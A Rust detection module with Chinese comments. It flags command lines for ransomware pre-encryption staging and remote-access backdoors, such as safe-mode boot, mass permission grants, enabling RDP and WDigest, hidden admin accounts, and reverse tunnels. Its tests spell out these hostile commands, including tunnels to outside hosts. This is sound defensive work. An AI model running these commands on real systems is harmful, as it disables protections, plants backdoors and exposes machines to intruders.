//! 远程访问后门与加密前铺路（对标 Sigma / Elastic 的持久化与防御削弱规则、
//! Conti 泄露手册、REvil / Snatch 安全模式加密、Ryuk / LockBit 放权）/ Backdoors and pre-encryption staging
//!
//! - 设置下次以安全模式启动：安全模式下杀软不加载，REvil、Snatch、BlackMatter 借此加密
//! - 批量把文件权限放给 Everyone、递归夺取所有权：保证加密器能改每个文件
//! - 用注册表 / PowerShell 打开远程桌面、开启 Restricted Admin（哈希直接登录 RDP）、开 WDigest 明文缓存
//! - 新建账户并加入管理员 / 远程桌面组，隐藏账户（名字以 $ 结尾）
//! - 端口转发（netsh portproxy）、反向隧道把 RDP / SSH 穿出去（plink、ssh -R、chisel、ngrok、cloudflared）
//!
//! 开发者日常的 ngrok / cloudflared 暴露网页服务不报，只认把远程桌面、SSH 端口暴露出去的写法。

use crate::domain::Severity;

use super::hit::{hit, Hit};

/// 远程桌面 / SSH / SMB 端口
const REMOTE_PORTS: &[&str] = &["3389", ":22", " 22", "445"];

/// 判定命令行（已转小写）；`name` 为进程名（小写）
pub fn check(cmd_l: &str, name: &str) -> Option<Hit> {
    let has = |s: &str| cmd_l.contains(s);
    let any = |list: &[&str]| list.iter().any(|s| cmd_l.contains(s));
    let reg_write = (has("reg ") || has("reg.exe")) && has(" add ") || any(&["set-itemproperty", "new-itemproperty", "sp ", "setdwordvalue"]);

    if has("bcdedit") && has("safeboot") && !has("/deletevalue") {
        return hit(Severity::High, "设置下次以安全模式启动（绕过杀软加密）", &["T1562.009"]);
    }
    if has("icacls") && has("/grant") && any(&["everyone:", "*s-1-1-0:", "everyone\":", "\"everyone\""]) && any(&[":f", ":(oi)(ci)f", ":(f)", ":m"]) && has("/t") {
        let root = any(&["c:\\*", "c:\\ ", "c:\\\" ", "d:\\*", "e:\\*", "\"c:\\\"", "c:\\\\*"]) || cmd_l.trim_end().ends_with(":\\");
        let sev = if root { Severity::Critical } else { Severity::High };
        return hit(sev, "批量把文件权限放给所有人", &["T1222.001"]);
    }
    if has("takeown") && has("/r") && any(&["c:\\", "d:\\", "e:\\"]) && !has("\\program files") {
        return hit(Severity::High, "递归夺取整个磁盘的文件所有权", &["T1222.001"]);
    }
    if reg_write && has("fdenytsconnections") && (has("/d 0") || has("-value 0") || has(" 0 ") || cmd_l.trim_end().ends_with(" 0")) {
        return hit(Severity::High, "通过注册表打开远程桌面", &["T1021.001", "T1112"]);
    }
    if reg_write && has("disablerestrictedadmin") && (has("/d 0") || has("-value 0")) {
        return hit(Severity::High, "开启 RDP 受限管理模式（可用哈希直接登录）", &["T1550.002", "T1112"]);
    }
    if reg_write && has("wdigest") && has("uselogoncredential") && (has("/d 1") || has("-value 1")) {
        return hit(Severity::Critical, "开启 WDigest 明文密码缓存", &["T1112", "T1003.001"]);
    }
    let net = matches!(name, "net.exe" | "net1.exe") || cmd_l.starts_with("net ") || has("net.exe ") || has("net1 ");
    if net && has(" localgroup") && has("/add") && any(&["administrators", "administrateurs", "administratoren", "remote desktop users", "\u{7ba1}\u{7406}\u{5458}"]) {
        return hit(Severity::High, "把账户加入管理员 / 远程桌面组", &["T1098", "T1136.001"]);
    }
    if net && has(" user ") && has("/add") {
        let hidden = cmd_l.split_whitespace().any(|w| w.len() > 1 && w.ends_with('$') && !w.starts_with('%'));
        return if hidden {
            hit(Severity::High, "新建隐藏账户（名字以 $ 结尾）", &["T1136.001", "T1564.002"])
        } else {
            hit(Severity::Medium, "新建本地账户", &["T1136.001"])
        };
    }
    if has("netsh") && has("portproxy") && has(" add ") {
        return hit(Severity::High, "端口转发（netsh portproxy）", &["T1090.001"]);
    }
    // 反向隧道：把本机远程桌面 / SSH 端口穿到外面
    let remote_port = any(REMOTE_PORTS);
    if (name.starts_with("plink") || has("plink.exe") || has("plink ")) && has("-r ") {
        return hit(Severity::High, "反向隧道（plink -R）", &["T1572", "T1021.001"]);
    }
    if (name == "ssh" || name == "ssh.exe" || cmd_l.starts_with("ssh ")) && has(" -r ") && has("3389") {
        return hit(Severity::High, "反向隧道把远程桌面穿出去（ssh -R）", &["T1572", "T1021.001"]);
    }
    if (name.starts_with("chisel") || has("chisel ")) && has(" client ") && (has(" r:") || has("socks")) {
        return hit(Severity::High, "反向隧道（chisel）", &["T1572", "T1090"]);
    }
    if (name.starts_with("ngrok") || has("ngrok ")) && has(" tcp ") && remote_port {
        return hit(Severity::High, "用 ngrok 把远程桌面 / SSH 暴露到公网", &["T1572", "T1021"]);
    }
    if (name.starts_with("cloudflared") || has("cloudflared ")) && (has("tcp://") || has("rdp://") || has("ssh://")) && remote_port {
        return hit(Severity::High, "用 cloudflared 把远程桌面 / SSH 暴露到公网", &["T1572", "T1021"]);
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_staging_and_backdoors() {
        let cases = [
            ("bcdedit /set {default} safeboot network", "bcdedit.exe", Severity::High),
            (r#"icacls "C:\*" /grant Everyone:F /T /C /Q"#, "icacls.exe", Severity::Critical),
            (r"icacls D:\Shares /grant Everyone:(OI)(CI)F /T", "icacls.exe", Severity::High),
            (r"takeown /F C:\ /R /D Y", "takeown.exe", Severity::High),
            (r#"reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f"#, "reg.exe", Severity::High),
            (r"Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name fDenyTSConnections -Value 0", "powershell.exe", Severity::High),
            (r"reg add HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f", "reg.exe", Severity::High),
            (r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f", "reg.exe", Severity::Critical),
            ("net localgroup administrators support /add", "net.exe", Severity::High),
            ("net user help$ P@ssw0rd! /add", "net.exe", Severity::High),
            ("net user backup P@ssw0rd! /add", "net.exe", Severity::Medium),
            ("netsh interface portproxy add v4tov4 listenport=8443 connectaddress=10.0.0.5 connectport=3389", "netsh.exe", Severity::High),
            ("plink.exe -ssh -P 443 -l u -pw p -R 0.0.0.0:3390:127.0.0.1:3389 1.2.3.4", "plink.exe", Severity::High),
            ("ssh -N -R 9000:localhost:3389 u@vps", "ssh", Severity::High),
            ("chisel client http://1.2.3.4:8080 R:socks", "chisel.exe", Severity::High),
            ("ngrok tcp 3389", "ngrok.exe", Severity::High),
            ("cloudflared access tcp --hostname x.example --url tcp://localhost:3389", "cloudflared.exe", Severity::High),
        ];
        for (cmd, name, sev) in cases {
            let h = check(&cmd.to_ascii_lowercase(), name).unwrap_or_else(|| panic!("漏报: {cmd}"));
            assert_eq!(h.severity, sev, "{cmd}");
        }
    }

    #[test]
    fn ignores_everyday_usage() {
        for (cmd, name) in [
            ("bcdedit /deletevalue {current} safeboot", "bcdedit.exe"),
            ("bcdedit /enum", "bcdedit.exe"),
            (r"icacls C:\Users\bob\project /grant bob:F /T", "icacls.exe"),
            (r"icacls C:\data\file.txt", "icacls.exe"),
            (r#"reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 1 /f"#, "reg.exe"),
            ("net user bob", "net.exe"),
            ("net localgroup administrators", "net.exe"),
            ("ngrok http 3000", "ngrok"),
            ("cloudflared tunnel --url http://localhost:8080", "cloudflared"),
            ("ssh -R 8080:localhost:3000 dev@box", "ssh"),
            ("netsh interface portproxy show all", "netsh.exe"),
            ("git push origin master", "git"),
        ] {
            assert!(check(&cmd.to_ascii_lowercase(), name).is_none(), "误报: {cmd}");
        }
    }
}
